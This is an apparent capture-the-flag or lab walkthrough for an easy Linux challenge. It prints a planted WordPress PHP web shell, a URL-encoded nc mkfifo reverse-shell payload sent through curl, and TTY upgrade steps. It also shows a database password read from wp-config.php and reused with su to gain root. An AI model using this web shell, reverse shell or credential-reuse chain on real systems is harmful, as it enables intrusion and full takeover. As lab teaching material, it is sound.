* **Difficulty**: Easy
* **Categories**: Credential Stuffing, WordPress
* **Description**: The user can interact with a web shell to execute commands as www-data. A credential can be uncovered within the web config files. Due to password reuse, this credential can be used to escalate your privileges to root. 
* **Author**: malwaredetective

After logging into the target, you discover an interesting note left behind by someone in a file named `pwned.txt`.

```
hacker@root-crawler-level-17:~$ cat pwned.txt
I've already established a foothold as www-data here: http://localhost/wp-content/plugins/webshell-plugin/webshell.php?cmd=id

I just need you to finish the job.

- malwaredetective
```

You can use `curl` to validate that the web shell exists and allows for code execution as the user `www-data`. 

```
hacker@root-crawler-level-17:~$ curl http://localhost/wp-content/plugins/webshell-plugin/webshell.php?cmd=id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Reviewing the payload, it appears to be a simple web shell that passes the `cmd` parameter to the `system()` function within PHP, allowing code execution.

```
hacker@root-crawler-level-17:~$ curl http://localhost/wp-content/plugins/webshell-plugin/webshell.php?cmd=cat+webshell.php
<?php
/**
* Plugin Name: Custom PHP WebShell
* Plugin URI:
* Description: Custom PHP WebShell
* Version: 1.0
* Author: malwaredetective
*/
system($_REQUEST["cmd"]);
?>
```

Going forward, we can continue our enumeration by using this web shell or try and upgrade our connection to a reverse shell. To upgrade to a reverse shell, we will need to open multiple sessions so that we can create a listener and execute our payload at the same time. We can do this by launching a second SSH session or just by leveraging `tmux` to create multiple sessions. 

There are multiple resources available to generate reverse shells, but https://www.revshells.com/ is my preferred resource. Using this tool, we can craft a basic reverse shell using the `nc mkfifo` technique. This shell will attempt to establish a network connection with the localhost on port 4444. 

<img width="729" height="637" alt="image" src="https://github.com/user-attachments/assets/5f76490f-ca10-4994-9070-b700ee7ccff0" />

Before executing the script, update the encoding toggle at the bottom of the web page to `URL Encoding` to automatically URL encode our payload so that it can be passed to our web shell with curl without errors: `rm%20%2Ftmp%2Ff%3Bmkfifo%20%2Ftmp%2Ff%3Bcat%20%2Ftmp%2Ff%7C%2Fbin%2Fsh%20-i%202%3E%261%7Cnc%20127.0.0.1%204444%20%3E%2Ftmp%2Ff`.

Next, start our listener on a separate terminal: `nc -lvnp 4444` and send our payload to the web shell. 

```
hacker@root-crawler-level-17:~$ nc -lvnp 4444
Listening on 0.0.0.0 4444
```

```
hacker@root-crawler-level-17:~$ curl http://localhost/wp-content/plugins/webshell-plugin/webshell.php?cmd=rm%20%2Ftmp%2Ff%3Bmkfifo%20%2Ftmp%2Ff%3Bcat%20%2Ftmp%2Ff%7C%2Fbin%2Fsh%20-i%202%3E%261%7Cnc%20127.0.0.1%204444%20%3E%2Ftmp%2Ff
```

After executing the payload, we receive a connection back as the user `www-data`.

```
hacker@root-crawler-level-17:~$ nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 52846
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Before going any further, lets upgrade our TTY to provide us with some additional quality of life. 

1. `python3 -c 'import pty; pty.spawn("/bin/bash")'`
2. `ctrl + z` to background your session.
3. `echo $TERM && tput lines && tput cols` to capture terminal variables.
4. `stty raw -echo; fg` to foreground your reverse shell.
5. Within your terminal, configure your environment variables.
	```
	reset
	export SHELL=bash
	export TERM=xterm-256color
	stty rows 61 columns 236
	```

Now with an updated shell, we can continue enumerating the target. After exploiting a web application, one of the first things you should check are if any configuration files leak sensitive data. For WordPress, the configuration data is typically stored within a file named `wp-config.php` within the WordPress sites root directory. 

```
www-data@root-crawler-level-17:/var/www/html$ cat wp-config.php
<?php
define( 'DB_NAME', 'wordpress_db' );
define( 'DB_USER', 'wordpress-user' );
define( 'DB_PASSWORD', '\$uper\$ecureP@55w0rd!123' );
define( 'DB_HOST', 'localhost' );
define( 'DB_CHARSET', 'utf8' );
define( 'DB_COLLATE', '' );
// ... (rest of salts & keys)
$table_prefix = 'wp_';
define( 'WP_DEBUG', false );
if ( ! defined( 'ABSPATH' ) ) {
        define( 'ABSPATH', __DIR__ . '/' );
}
require_once ABSPATH . 'wp-settings.php';
```

Reviewing `/var/www/html/wp-config.php`, we identify the credentials used by WordPress to interact with it's local database: `$uper$ecureP@55w0rd!123`. 

> Since the password contained special characters, the `\` character was used within the configuration file to escape them but it's not actually part of the password. 

After identifying a new set of credentials, our next course of action should be to use them against other users within the environment to see if password re-use is in play. Using this technique, we discover that we can authenticate to the root user with the credentials `root:$uper$ecureP@55w0rd!123`. 

```
www-data@root-crawler-level-17:/var/www/html$ su root
Password:
root@root-crawler-level-17:/var/www/html# id
uid=0(root) gid=0(root) groups=0(root)
```




